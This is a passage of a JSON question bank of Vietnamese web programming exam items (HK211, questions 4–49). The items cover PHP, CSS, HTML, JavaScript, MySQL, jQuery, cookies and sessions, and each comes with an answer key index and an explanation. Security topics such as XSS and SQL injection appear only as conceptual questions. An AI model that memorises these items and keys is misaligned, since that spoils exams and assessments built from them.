   "options": [
    "`set_cookie()`",
    "`cookie()`",
    "`header()`",
    "`session_id()`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 4",
   "why": "Hàm quen thuộc là `setcookie()` (**viết liền**), nhưng nó không có trong 4 phương án. Cookie thực chất là một HTTP header, nên tạo được bằng:\n```php\nheader(\"Set-Cookie: user=An; path=/\");\n```\n**Tránh nhầm:** `set_cookie()` có dấu gạch dưới là hàm không tồn tại.",
   "lo": "L.O.2.2",
   "exam": 4,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 5",
   "q": "Thuộc tính CSS nào sau đây được dùng để tạo hiệu ứng chữ in đậm (bold)?",
   "options": [
    "`font-variant`",
    "`font-family`",
    "`font-weight`",
    "`font-style`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 5",
   "why": "• `font-weight`: độ đậm (`bold`, 100–900).\n• `font-style`: nghiêng (`italic`).\n• `font-family`: tên phông.\n• `font-variant`: chữ hoa nhỏ (`small-caps`).",
   "lo": "L.O.1.2",
   "exam": 5,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 6",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$a = 1;\n$b = 2;\necho ($a !== $b);\n```",
   "options": [
    "Error",
    "False",
    "1",
    "1 !== 2"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 6",
   "why": "`1 !== 2` là `true`. Khi `echo`, `true` in ra **1**, còn `false` in ra **chuỗi rỗng** (không in gì).",
   "lo": "L.O.2.1",
   "exam": 6,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 7",
   "q": "Giả sử chúng ta muốn thiết kế các phần tử block xếp chồng lên nhau thành nhiều lớp, thuộc tính CSS nào sau đây sẽ được sử dụng để quy định thứ tự các lớp?",
   "options": [
    "`x-index`",
    "`s-index`",
    "`d-index`",
    "`z-index`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 7",
   "why": "`z-index` lớn hơn thì nằm trên. Nó chỉ có tác dụng với phần tử có `position` khác `static` (hoặc là flex/grid item).",
   "lo": "L.O.1.2",
   "exam": 7,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 8",
   "q": "Cho trang web được áp dụng đoạn mã CSS3 dưới đây. Hãy chọn phát biểu đúng nhất?\n```css\nbody { background-color: red; }\n@media screen and (max-width: 992px) {\n  body { background-color: blue; }\n}\n```",
   "options": [
    "Màu nền là xanh (blue) trên tất cả các kích thước màn hình",
    "Màu nền là đỏ (red) trên tất cả các kích thước màn hình",
    "Màu nền là xanh (blue) khi thiết bị có độ rộng màn hình là 640px",
    "Màu nền là xanh (blue) khi thiết bị có độ rộng màn hình là 1024px"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 8",
   "why": "`max-width: 992px` nghĩa là **từ 992px trở xuống**.\n1. 640 ≤ 992: khớp, quy tắc viết sau đè lên, nền xanh.\n2. 1024 > 992: không khớp, nền đỏ.\nSo với đề HK202: nếu `@media` đặt **trước** quy tắc đỏ thì nền luôn đỏ.",
   "lo": "L.O.1.2",
   "exam": 8,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 9",
   "q": "Chọn cách khai báo đúng nhất trong ngôn ngữ HTML5 để tạo ra một liên kết cho địa chỉ e-mail?",
   "options": [
    "`<mail>example@email.com</mail>`",
    "`<a href=\"example@email.com\">example@email.com</a>`",
    "`<href=\"mailto:example@email.com\">`",
    "`<a href=\"mailto:example@email.com\">example@email.com</a>`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 9",
   "why": "Cần thẻ `<a>` và tiền tố **mailto:**. Thiếu `mailto:` thì trình duyệt hiểu là một trang tên `example@email.com`. Tương tự, số điện thoại dùng `tel:`.",
   "lo": "L.O.1.2",
   "exam": 9,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 10",
   "q": "Trong ngôn ngữ lập trình javascript, tên biến nào sau đây là không hợp lệ?",
   "options": [
    "`var21`",
    "`VAR21`",
    "`_temp`",
    "`21var`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 10",
   "why": "Tên biến bắt đầu bằng chữ cái, `_` hoặc `$`, **không bắt đầu bằng số**. `VAR21` hợp lệ vì JS phân biệt hoa thường và chỉ `var` là từ khóa.",
   "lo": "L.O.1.2",
   "exam": 10,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 11",
   "q": "Chương trình thu thập thông tin các trang web của các cỗ máy tìm kiếm thường được gọi là?",
   "options": [
    "crawler, robot, inspector",
    "crawler, spider, inspector",
    "spider, robot, inspector",
    "crawler, spider, robot"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 11",
   "why": "Ba tên cùng nghĩa: **crawler**, **spider**, **robot** (bot). \"Inspector\" là công cụ xem mã trong trình duyệt.",
   "lo": "L.O.1.3",
   "exam": 11,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 12",
   "q": "Các thẻ HTML nào sau đây được sử dụng để tạo ra phần tử danh sách đổ xuống (Drop-Down)?",
   "options": [
    "`<input type=\"select\">`",
    "`<select>` và `<option>`",
    "`<datalist>` và `<option>`",
    "`<list>` và `<option>`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 12",
   "why": "`<select>` là hộp chọn, mỗi lựa chọn là một `<option>`. `<datalist>` chỉ là danh sách **gợi ý** cho `<input list=\"...\">`.",
   "lo": "L.O.1.2",
   "exam": 12,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 13",
   "q": "Thuộc tính trong các phần tử HTML5 dùng để định nghĩa CSS inline là?",
   "options": [
    "`type`",
    "`define`",
    "`link`",
    "`style`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 13",
   "why": "Ví dụ `<p style=\"color:red\">`. Phân biệt: **thuộc tính** `style` là inline, **thẻ** `<style>` là internal, thẻ `<link>` là external.",
   "lo": "L.O.1.2",
   "exam": 13,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 14",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$i = 0;\nfor (++$i; ++$i; ++$i) {\n    echo $i;\n    if ($i >= 4) break;\n}\n```",
   "options": [
    "22",
    "34",
    "24",
    "14"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 14",
   "why": "Chạy từng bước:\n1. Khởi tạo `++$i`: i = 1.\n2. Điều kiện `++$i`: i = 2, khác 0 nên đúng. In **2**.\n3. Cập nhật `++$i`: i = 3. Điều kiện `++$i`: i = 4, đúng. In **4**, rồi `break`.\nKết quả **24**.",
   "lo": "L.O.2.1",
   "exam": 14,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 15",
   "q": "Cho mã nguồn dưới đây, hãy cho biết màu của dòng chữ \"Môn học Lập trình web\"?\n```html\n<style>\n  .text span { color: red }\n  h1 span { color: black }\n  p span { color: yellow !important; }\n  div.text { color: blue !important; }\n  span.text { color: green }\n  h1 > span { color: orange }\n</style>\n<h1><div><p>\n  <span class=\"text\">Môn học Lập trình web</span>\n</p></div></h1>\n```",
   "options": [
    "Màu xanh lá cây (green)",
    "Màu vàng (yellow)",
    "Màu đỏ (red)",
    "Màu cam (orange)"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 15",
   "why": "Lọc từng quy tắc:\n1. `.text span`: cần span **nằm trong** phần tử class text. Không khớp.\n2. `div.text`: thẻ `<div>` không có class text. Không khớp.\n3. `h1 > span`: span không phải con trực tiếp của h1. Không khớp.\n4. Còn `h1 span`, `span.text` và `p span !important`.\n`!important` thắng mọi quy tắc thường, nên chữ **vàng**.",
   "lo": "L.O.1.2",
   "exam": 15,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 16",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$str = \"chess was played\";\necho strlen(substr($str, 3, 2));\n```",
   "options": [
    "1",
    "3",
    "2",
    "Array"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 16",
   "why": "`substr($str, 3, 2)` lấy **2 ký tự** từ vị trí 3 (đếm từ 0): c0 h1 e2 **s3 s4** → `\"ss\"`. `strlen(\"ss\")` = **2**.",
   "lo": "L.O.2.1",
   "exam": 16,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 17",
   "q": "Loại cookie nào sau đây vẫn tồn tại ngay cả khi người dùng đóng trình duyệt web?",
   "options": [
    "Session",
    "Permanent",
    "Second-party",
    "Third-party"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 17",
   "why": "**Permanent (persistent) cookie** có thời hạn `expires`. **Session cookie** không đặt thời hạn nên mất khi đóng trình duyệt.",
   "lo": "L.O.2.2",
   "exam": 17,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 18",
   "q": "Đáp án nào dưới đây là chuỗi được viết theo đúng cú pháp JSON?",
   "options": [
    "`{ students:[\"Alex\", \"Alvin\", \"Bobby\"] }`",
    "`{ \"students\":[\"Alex\", \"Alvin\", \"Bobby\"] }`",
    "`{ students=[\"Alex\", \"Alvin\", \"Bobby\"] }`",
    "`{ \"students\":[{\"Alex\", \"Alvin\", \"Bobby\"]} }`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 18",
   "why": "Quy tắc JSON:\n1. Khóa đặt trong **nháy kép**.\n2. Dùng dấu `:` giữa khóa và giá trị, không dùng `=`.\n3. Các ngoặc phải đóng đúng thứ tự. Phương án D mở `[{` nhưng đóng `]}`.",
   "lo": "L.O.1.1",
   "exam": 18,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 19",
   "q": "Khi sử dụng các phương thức hỗ trợ AJAX của thư viện jQuery như `$.ajax()`, `$.get()`, `$.post()`, tham số bắt buộc phải khai báo là?",
   "options": [
    "`url`",
    "`method`",
    "`data`",
    "`headers`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 19",
   "why": "Phải biết gửi tới **đâu**. `method` mặc định là GET; `data` và `headers` là tùy chọn.",
   "lo": "L.O.1.2",
   "exam": 19,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 20",
   "q": "Có bao nhiêu lỗi trong tài liệu HTML5 bên dưới? (Đề gốc là ảnh chụp cả trang, ở đây chỉ trích dòng cần xét; các dòng khác đều đúng.)\n```html\n<link href=\"style.css\" type=\"stylesheet\" title=\"center\"/>\n```",
   "options": [
    "1 lỗi",
    "3 lỗi",
    "Không có lỗi",
    "2 lỗi"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 20",
   "why": "Thẻ `<link>` nạp CSS phải có `rel=\"stylesheet\"`. Đề viết nhầm thành `type=\"stylesheet\"`. Dạng đúng:\n```html\n<link rel=\"stylesheet\" href=\"style.css\" type=\"text/css\">\n```",
   "lo": "L.O.4.2",
   "exam": 20,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 21",
   "q": "Hàm nào sau đây trong thư viện mysqli trả về số lượng hàng (rows) bị ảnh hưởng bởi các câu truy vấn INSERT, UPDATE, DELETE?",
   "options": [
    "`mysqli_changed_rows()`",
    "`mysqli_affected_rows()`",
    "`mysqli_new_rows()`",
    "`mysqli_num_rows()`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 21",
   "why": "• `mysqli_affected_rows($conn)`: INSERT, UPDATE, DELETE. Tham số là **kết nối**.\n• `mysqli_num_rows($result)`: SELECT. Tham số là **kết quả**.",
   "lo": "L.O.3.3",
   "exam": 21,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 22",
   "q": "Loại tấn công ứng dụng web nào sau đây trong đó kẻ tấn công chèn mã độc javascript vào các trang web để thực thi trên trình duyệt của nạn nhân?",
   "options": [
    "Command injection",
    "Cross-Site Scripting",
    "Buffer overflows",
    "Path traversal attack"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 22",
   "why": "Từ khóa nhận ra: **JavaScript** + **trình duyệt nạn nhân** = XSS. Command injection chạy lệnh hệ điều hành trên **server**; path traversal đọc tệp bằng `../`.",
   "lo": "L.O.4.3",
   "exam": 22,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 23",
   "q": "Ứng dụng nào dưới đây không phải là một cỗ máy tìm kiếm web (search engine)?",
   "options": [
    "Altavista",
    "Yahoo",
    "Google",
    "Gmail"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 23",
   "why": "Gmail là dịch vụ **thư điện tử**. Altavista là máy tìm kiếm ra đời trước Google, nay đã đóng.",
   "lo": "L.O.1.3",
   "exam": 23,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 24",
   "q": "Trong javascript và DOM, thuộc tính nào sau đây không tồn tại trong đối tượng `location`?",
   "options": [
    "`host`",
    "`path`",
    "`hostname`",
    "`protocol`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 24",
   "why": "Tên đúng là **pathname**. Với `https://a.com:8080/shop/list.php?p=2#top`:\n• `protocol` = `https:`\n• `host` = `a.com:8080`, `hostname` = `a.com`\n• `pathname` = `/shop/list.php`\n• `search` = `?p=2`, `hash` = `#top`",
   "lo": "L.O.1.2",
   "exam": 24,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 25",
   "q": "Chọn phát biểu đúng nhất về phần tử meta mô tả (description) trong tài liệu HTML?",
   "options": [
    "Phần tử meta mô tả chứa thông tin mô tả ngắn về trang web",
    "Phần tử meta mô tả chứa thông tin mô tả được hiển thị phía trên URL của trang web trong trang kết quả tìm kiếm của Google",
    "Thông tin trong phần tử meta mô tả không xuất hiện trong trang kết quả tìm kiếm của Google",
    "Phần tử meta mô tả chứa danh sách từ khoá của trang web"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 25",
   "why": "`<meta name=\"description\" content=\"...\">` là đoạn tóm tắt ngắn. Google thường hiện nó **bên dưới** tiêu đề và URL. Danh sách từ khóa thuộc `meta keywords`.",
   "lo": "L.O.1.3",
   "exam": 25,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 26",
   "q": "Trong chương trình PHP sử dụng thư viện mysqli, phát biểu nào sau đây có thể được dùng để chọn cơ sở dữ liệu có tên là dbname",
   "options": [
    "`mysqli=select_db('dbname');`",
    "`mysqli->select_db('dbname');`",
    "`$mysqli=select_db('dbname');`",
    "`$mysqli->select_db('dbname');`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 26",
   "why": "Biến PHP có `$`, gọi phương thức của object bằng `->`. Dạng thủ tục tương đương: `mysqli_select_db($conn, 'dbname')`.",
   "lo": "L.O.3.3",
   "exam": 26,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 27",
   "q": "Phát biểu nào dưới đây là đúng để khai báo một mảng (array) trong ngôn ngữ PHP?",
   "options": [
    "`$season = \"summer\" , \"winter\" , \"spring\" , \"autumn\";`",
    "`$season = new array(\"summer\" , \"winter\" , \"spring\" , \"autumn\");`",
    "`$season = array[\"summer\" , \"winter\" , \"spring\" , \"autumn\"];`",
    "`$season = array(\"summer\" , \"winter\" , \"spring\" , \"autumn\");`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 27",
   "why": "Hai cách đúng: `array(...)` với **ngoặc tròn**, hoặc `[...]`. PHP không dùng `new array` (`new Array` là của JavaScript).",
   "lo": "L.O.2.1",
   "exam": 27,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 28",
   "q": "Trong các loại đơn vị được định nghĩa trong CSS3, loại nào định nghĩa giá trị tương đối với kích thước chữ của phần tử gốc của tài liệu?",
   "options": [
    "`ch`",
    "`rem`",
    "`em`",
    "`px`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 28",
   "why": "**rem = root em**: theo cỡ chữ của `<html>`. `em` theo cỡ chữ của phần tử cha (hoặc chính nó). Ví dụ html 16px thì `2rem` = 32px ở mọi nơi.",
   "lo": "L.O.1.2",
   "exam": 28,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 29",
   "q": "Loại thông tin nào sau đây không nên được lưu trữ trong cookie?",
   "options": [
    "Thông tin username và password của người dùng",
    "Session ID",
    "Thông tin giỏ hàng",
    "Tất cả đều đúng"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 29",
   "why": "Cookie nằm trên máy người dùng, đọc và sửa được, nên không chứa mật khẩu. Session ID thì thường nằm trong cookie để cơ chế session chạy được.",
   "lo": "L.O.4.3",
   "exam": 29,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 30",
   "q": "Để ngăn chặn tấn công SQL Injection trong ứng dụng web, một trong những cách chúng ta có thể làm là?",
   "options": [
    "Đặt mật khẩu mạnh cho người dùng truy xuất cơ sở dữ liệu",
    "Mã hoá thông tin mật khẩu của người dùng",
    "Kiểm tra dữ liệu đầu vào của người dùng",
    "Mã hoá thông tin lưu trữ trong cookie"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 30",
   "why": "SQL Injection xảy ra vì dữ liệu nhập bị ghép thẳng vào câu SQL. Vì vậy phải kiểm tra đầu vào, và tốt nhất là dùng **prepared statement**. Mật khẩu mạnh hay mã hóa không ngăn được việc chèn câu lệnh.",
   "lo": "L.O.4.3",
   "exam": 30,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 31",
   "q": "Trong MySQL, câu truy vấn nào chọn tất cả các record trong bảng students có lname là \"Hoa\" hoặc \"Lan\", và age lớn hơn hoặc bằng 20?",
   "options": [
    "`SELECT * FROM students WHERE lname = 'Hoa' AND lname = 'Lan' OR age >= 20`",
    "`SELECT * FROM students WHERE lname = 'Lan' AND lname = 'Hoa' AND age >= 20`",
    "`SELECT * FROM students WHERE lname = 'Hoa' OR lname = 'Lan' OR age >= 20`",
    "`SELECT * FROM students WHERE lname = 'Lan' OR lname = 'Hoa' AND age >= 20`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 31",
   "why": "LMS chấm **D**, và D gần đúng nhất vì có OR giữa hai tên và AND với tuổi.\n**Lưu ý:** `AND` được tính **trước** `OR`, nên D thật ra lấy cả bạn \"Lan\" dưới 20 tuổi. Câu viết đúng phải có ngoặc:\n```sql\nWHERE (lname = 'Lan' OR lname = 'Hoa') AND age >= 20\n```\nKhi viết tay ở phần tự luận, nhớ thêm ngoặc.",
   "lo": "L.O.3.2",
   "exam": 31,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 32",
   "q": "Chọn phát biểu đúng trong các phát biểu dưới đây về AJAX?",
   "options": [
    "Không thể sử dụng AJAX trên các trình duyệt web đã vô hiệu hoá javascript",
    "Đối tượng XMLHttpRequest có thể được vô hiệu hoá (disabled) trong cửa sổ cấu hình của trình duyệt web",
    "AJAX là một ngôn ngữ lập trình",
    "Đối tượng XMLHttpRequest hỗ trợ phương thức có tên là \"quit\""
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 32",
   "why": "AJAX là **kỹ thuật** dùng JavaScript, tắt JS thì không chạy. Phương thức để hủy request tên là `abort()`, không phải `quit`.",
   "lo": "L.O.1.2",
   "exam": 32,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 33",
   "q": "Chọn phát biểu đúng khi sử dụng PHP session cho ứng dụng web?",
   "options": [
    "Hàm `session_destroy()` xoá tất cả thông tin được lưu trong biến siêu toàn cục `$_SESSION`",
    "PHP session được tạo sử dụng hàm `sessions_start()`",
    "Session được sử dụng để lưu thông tin của người dùng trong ứng dụng web",
    "Trình duyệt web sẽ báo lỗi nếu ứng dụng web không sử dụng session"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 33",
   "why": "**Bẫy ở A:** `session_destroy()` xóa dữ liệu phiên **trên server**, nhưng mảng `$_SESSION` trong lần chạy hiện tại vẫn còn giá trị. Muốn xóa mảng phải dùng `session_unset()` hoặc `$_SESSION = []`.\n**Bẫy ở B:** thừa chữ s, tên đúng là `session_start()`.",
   "lo": "L.O.2.2",
   "exam": 33,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 34",
   "q": "Hãy cho biết bộ chọn CSS đúng để chọn các phần tử `<a>` có thuộc tính `href` bắt đầu bằng chuỗi https?",
   "options": [
    "`a > [href^=value]`",
    "`a[href$=value]`",
    "`a[href*=value]`",
    "`a[href^=https]`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 34",
   "why": "• `^=` bắt đầu bằng\n• `$=` kết thúc bằng\n• `*=` có chứa\n**Mẹo nhớ:** giống biểu thức chính quy, `^` là đầu, `$` là cuối.",
   "lo": "L.O.1.2",
   "exam": 34,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 35",
   "q": "Sơ đồ trang web (sitemap) là một tập tin chứa dữ liệu theo định dạng nào sau đây?",
   "options": [
    "json",
    "txt",
    "rss",
    "xml"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 35",
   "why": "Dạng chuẩn là `sitemap.xml`, liệt kê URL kèm `<lastmod>`, `<changefreq>`, `<priority>`. Còn `robots.txt` mới là tệp txt.",
   "lo": "L.O.1.3",
   "exam": 35,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 36",
   "q": "Đoạn mã javascript bên dưới sẽ cho ra kết quả gì trong console?\n```js\nvar event = {};\nevent.Month = \"May\";\nthis = event;\nthis.day = 11;\nconsole.log(event.Month + \" --- \" + event.day);\n```",
   "options": [
    "May --- 11",
    "undefined --- 11",
    "Báo lỗi cú pháp",
    "May --- undefined"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 36",
   "why": "`this` là từ khóa, **không gán được**. JS báo `SyntaxError: Invalid left-hand side in assignment` ngay khi đọc mã, nên không dòng nào chạy.",
   "lo": "L.O.1.2",
   "exam": 36,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 37",
   "q": "Đoạn mã javascript bên dưới sẽ cho ra kết quả gì trong console?\n```js\nvar a = '20';\nvar b = a = 30;\nconsole.log(a + b);\n```",
   "options": [
    "50",
    "2030",
    "60",
    "'20'30"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 37",
   "why": "Phép gán chạy từ **phải sang trái**: `a = 30` trước, rồi `b = 30`. Lúc này `a` là số 30, không còn là chuỗi `'20'`. 30 + 30 = **60**.",
   "lo": "L.O.1.2",
   "exam": 37,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 38",
   "q": "Đoạn mã javascript bên dưới lần lượt in ra những số nào trong console?\n```js\nvar a = 0;\nvar b = 0;\nwhile (a < 3) {\n  a++;\n  b += a;\n  console.log(b);\n}\n```",
   "options": [
    "123",
    "136",
    "01",
    "013"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 38",
   "why": "1. a = 1, b = 0 + 1 = **1**\n2. a = 2, b = 1 + 2 = **3**\n3. a = 3, b = 3 + 3 = **6**, dừng vì a < 3 sai.",
   "lo": "L.O.1.2",
   "exam": 38,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 39",
   "q": "Trong ngôn ngữ PHP, chúng ta sử dụng hàm nào dưới đây để chuyển hướng (redirect) trang web?",
   "options": [
    "`forward()`",
    "`header()`",
    "`location()`",
    "`redirect()`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 39",
   "why": "```php\nheader(\"Location: info.php\");\nexit;\n```\nNhớ hai điều: gọi **trước** khi xuất HTML, và thêm `exit` để mã phía sau không chạy tiếp.",
   "lo": "L.O.2.1",
   "exam": 39,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 40",
   "q": "Loại phương thức nào của HTML Form nối dữ liệu người dùng vào địa chỉ của trang web, tách biệt bằng dấu chấm hỏi (?)",
   "options": [
    "GET",
    "PUT",
    "POST",
    "GET và PUT"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 40",
   "why": "GET đưa dữ liệu lên URL nên bookmark và chia sẻ được, nhưng không dùng cho mật khẩu. HTML form chỉ hỗ trợ `get` và `post`, không có `put`.",
   "lo": "L.O.2.2",
   "exam": 40,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 41",
   "q": "Trong ngôn ngữ PHP, chúng ta sử dụng hàm nào sau đây để bắt đầu một session?",
   "options": [
    "`begin_session()`",
    "`session_begin()`",
    "`start_session()`",
    "`session_start()`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 41",
   "why": "Các hàm session đều bắt đầu bằng `session_`: `session_start`, `session_unset`, `session_destroy`, `session_id`, `session_regenerate_id`.",
   "lo": "L.O.2.2",
   "exam": 41,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 42",
   "q": "Phương thức nào sau đây không phải là một phương thức hợp lệ trong giao thức HTTP?",
   "options": [
    "POST",
    "OPTION",
    "CREATE",
    "PUT"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 42",
   "why": "Các phương thức HTTP: GET, POST, PUT, PATCH, DELETE, HEAD, **OPTIONS**. Không có CREATE; tạo mới tài nguyên dùng POST.\n**Lưu ý:** đề in \"OPTION\" thiếu chữ S. LMS chấm CREATE.",
   "lo": "L.O.1.1",
   "exam": 42,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 43",
   "q": "Câu truy vấn nào chọn tất cả các record trong bảng students có name bắt đầu bằng chữ cái p?",
   "options": [
    "`SELECT * FROM students WHERE name LIKE '%p%'`",
    "`SELECT * FROM students WHERE name LIKE '_p%'`",
    "`SELECT * FROM students WHERE name LIKE 'p%'`",
    "`SELECT * FROM students WHERE name LIKE '%p'`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 43",
   "why": "`%` = nhiều ký tự bất kỳ (kể cả không có), `_` = **đúng một** ký tự.\n• `'p%'` bắt đầu bằng p\n• `'%p'` kết thúc bằng p\n• `'%p%'` có chứa p\n• `'_p%'` ký tự thứ hai là p",
   "lo": "L.O.3.2",
   "exam": 43,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 44",
   "q": "Trong tài liệu HTML, các liên kết ở trạng thái đã viếng thăm (visited) có màu chữ mặc định là?",
   "options": [
    "Đen (#000000)",
    "Xanh (#0000FF)",
    "Đỏ (#FF0000)",
    "Tím (#660099)"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 44",
   "why": "Mặc định: chưa vào là **xanh dương**, đã vào là **tím**, đang bấm (active) là **đỏ**.",
   "lo": "L.O.1.2",
   "exam": 44,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 45",
   "q": "Có thể sử dụng công cụ nào sau đây để quản lý các tài khoản trong hệ quản trị cơ sở dữ liệu MySQL?",
   "options": [
    "FileZilla",
    "Windows",
    "PHPMyAdmin",
    "DB2"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 45",
   "why": "phpMyAdmin là công cụ web quản trị MySQL (tài khoản, bảng, import/export). FileZilla truyền tệp qua FTP; DB2 là một hệ quản trị CSDL khác.",
   "lo": "L.O.3.3",
   "exam": 45,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 46",
   "q": "Phát biểu jQuery nào dưới đây xoá tất cả các phần tử con của phần tử có id là notif?",
   "options": [
    "`$(\".notif\").empty();`",
    "`$(\".notif\").remove();`",
    "`$(\"#notif\").remove();`",
    "`$(\"#notif\").empty();`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 46",
   "why": "• `.empty()` xóa **bên trong**, giữ lại chính phần tử.\n• `.remove()` xóa **luôn phần tử**.\nChọn theo id dùng `#`, theo class dùng `.`. Đề gốc ghi \"id là result\" nhưng cả 4 phương án đều dùng `notif`, đây là lỗi in.",
   "lo": "L.O.1.2",
   "exam": 46,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 47",
   "q": "Câu truy vấn MySQL nào sau đây được sử dụng để tạo một bảng dữ liệu?",
   "options": [
    "`CREATE TABLE table_name (column_name column_type);`",
    "`CREATE table_name (column_type column_name);`",
    "`CREATE TABLE table_name (column_type column_name);`",
    "`CREATE table_name (column_name column_type);`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 47",
   "why": "Thứ tự là **tên cột trước, kiểu sau**: `CREATE TABLE users (id INT, name VARCHAR(50));`. Ngược với C/Java (kiểu trước, tên sau).",
   "lo": "L.O.3.1",
   "exam": 47,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 48",
   "q": "Trong jQuery, `$(\"div#myDiv > .para\")` sẽ trả về các phần tử nào?",
   "options": [
    "Các phần tử có `class=\"para\"` là con của các phần tử có tên thẻ là div và có `id=\"myDiv\"`",
    "Các phần tử có `class=\"para\"` hoặc có `id=\"myDiv\"`",
    "Các phần tử có `id=\"myDiv\"` nằm bên trong các phần tử có tên thẻ là div và có `class=\"para\"`",
    "Các phần tử có `class=\"para\"` và có `id=\"myDiv\"`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 48",
   "why": "Đọc bộ chọn: `div#myDiv` là thẻ div **có** id myDiv (viết liền), `>` là con trực tiếp, `.para` là class para. Dấu phẩy mới mang nghĩa \"hoặc\".",
   "lo": "L.O.1.2",
   "exam": 48,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 49",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$x = 1;\nif ($x == 2)\n    echo \"BK\";\nelse if ($x = 2)\n    echo $x;\nelse\n    echo \"HCM\";\n```",
   "options": [
    "2",
    "2HCM",
    "BK",
    "HCM"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 49",
